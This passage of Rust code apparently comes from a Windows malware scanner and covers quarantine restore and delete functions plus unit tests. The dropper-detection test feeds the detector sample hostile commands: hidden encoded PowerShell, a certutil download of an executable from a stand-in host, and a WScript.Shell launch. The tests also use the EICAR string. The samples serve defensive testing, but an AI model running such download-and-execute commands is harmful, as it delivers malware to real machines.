    let meta = qdir.join(format!("{}.qmeta", item.id));
    let mut data = fs::read(&yq).map_err(|e| e.to_string())?;
    xor_transform(&mut data, 0);
    if let Some(par) = item.original_path.parent() {
        let _ = fs::create_dir_all(par);
    }
    let mut f = File::create(&item.original_path).map_err(|e| e.to_string())?;
    f.write_all(&data).map_err(|e| e.to_string())?;
    let _ = fs::remove_file(yq);
    let _ = fs::remove_file(meta);
    Ok(add_exclusion(&item.original_path))
}

pub fn delete_quarantine(item: &QuarantineItem) {
    let qdir = quarantine_dir();
    let _ = fs::remove_file(qdir.join(format!("{}.yq", item.id)));
    let _ = fs::remove_file(qdir.join(format!("{}.qmeta", item.id)));
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn computes_shannon_entropy_correctly() {
        let zeroes = vec![0u8; 4096];
        assert!(shannon_entropy(&zeroes) < 0.01);
        let mut s = 0x1234_5678u32;
        let pseudo_random: Vec<u8> = (0..4096).map(|_| {
            s = s.wrapping_mul(1664525).wrapping_add(1013904223);
            (s >> 16) as u8
        }).collect();
        assert!(shannon_entropy(&pseudo_random) > 7.9);
    }

    #[test]
    fn detects_obfuscated_script_and_lnk_droppers() {
        assert!(inspect_script_bytes("ps1", b"powershell -w hidden -EncodedCommand aQBlAHgA").is_some());
        assert!(inspect_script_bytes("bat", b"certutil -urlcache -split -f http://bad.site/a.exe").is_some());
        assert!(inspect_script_bytes("js", b"new ActiveXObject('WScript.Shell').Run('powershell -enc ZQBjAGgAbwA=')").is_some());
        // Legitimate hyphenated words / JS code without WSH must never trigger `-enc` false positives.
        assert!(inspect_script_bytes("ps1", b"# powershell decode-and-encode helper\n# newsticker-enclosure-face").is_none());
        assert!(inspect_script_bytes("js", b"if (shell === 'powershell' && flag === '-encodedcommand') return true;").is_none());
        assert!(is_js_package_library("js", r"c:\users\azis\appdata\roaming\npm\node_modules\openclaw\dist\index.js"));
        assert!(inspect_script_bytes("bat", b"@echo off\necho Hello Gaming World!").is_none());
    }

    #[test]
    fn cng_md5_matches_known_eicar_vector() {
        let eicar = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
        let md5 = md5_digest(eicar).unwrap();
        assert_eq!(to_hex(&md5), "44d88612fea8a8f36de82e1278abb02f");
    }

    #[test]
    fn exclusion_prefix_respects_directory_boundaries() {
        let ex = vec![PathBuf::from(r"G:\SteamLibrary")];
        assert!(is_excluded(Path::new(r"g:\steamlibrary\steamapps\common\game.exe"), &ex));
        assert!(!is_excluded(Path::new(r"G:\SteamLibraryBackup\trojan.exe"), &ex));
    }

    #[test]
    fn quarantine_xor_round_trip_preserves_exact_bytes() {
        let payload = b"MZ\x90\x00test-binary-payload-12345";
        let mut buf = payload.to_vec();
        xor_transform(&mut buf, 0);
        assert_ne!(&buf[..], payload);
        xor_transform(&mut buf, 0);
        assert_eq!(&buf[..], payload);
    }

    #[test]
    fn lists_scan_drives_and_skips_protected_junctions() {
        let drives = list_scan_drives();
        assert!(!drives.is_empty());
        assert!(drives.contains(&'C'));
        assert!(is_skippable_system_dir(r"c:\system volume information"));
        assert!(should_skip_slow_wintrust(r"c:\windows\winsxs\amd64_foo\bar.dll"));
        assert!(!should_skip_slow_wintrust(r"c:\users\azis\downloads\test.exe"));
        let deep = drive_deep_roots(Some('C'), &drives);
        assert_eq!(deep, vec![PathBuf::from(r"C:\")]);
        assert!(is_skippable_system_dir(r"c:\programdata\microsoft\windows\containers\layers\abc"));
        assert_eq!(classify_wintrust_code(0), SigStatus::Signed);
        assert_eq!(classify_wintrust_code(0x800B_0100), SigStatus::Unsigned);
        assert_eq!(classify_wintrust_code(0x8009_6010), SigStatus::Invalid);
        assert_eq!(classify_wintrust_code(0x800B_0109), SigStatus::Unknown);
        assert!(should_suppress_osint_hit("TweetFeed.Malware", SigStatus::Signed));
        assert!(!should_suppress_osint_hit("TweetFeed.Malware", SigStatus::Unsigned));
        assert!(!should_suppress_osint_hit("Trojan.AgentTesla", SigStatus::Signed));
    }
}
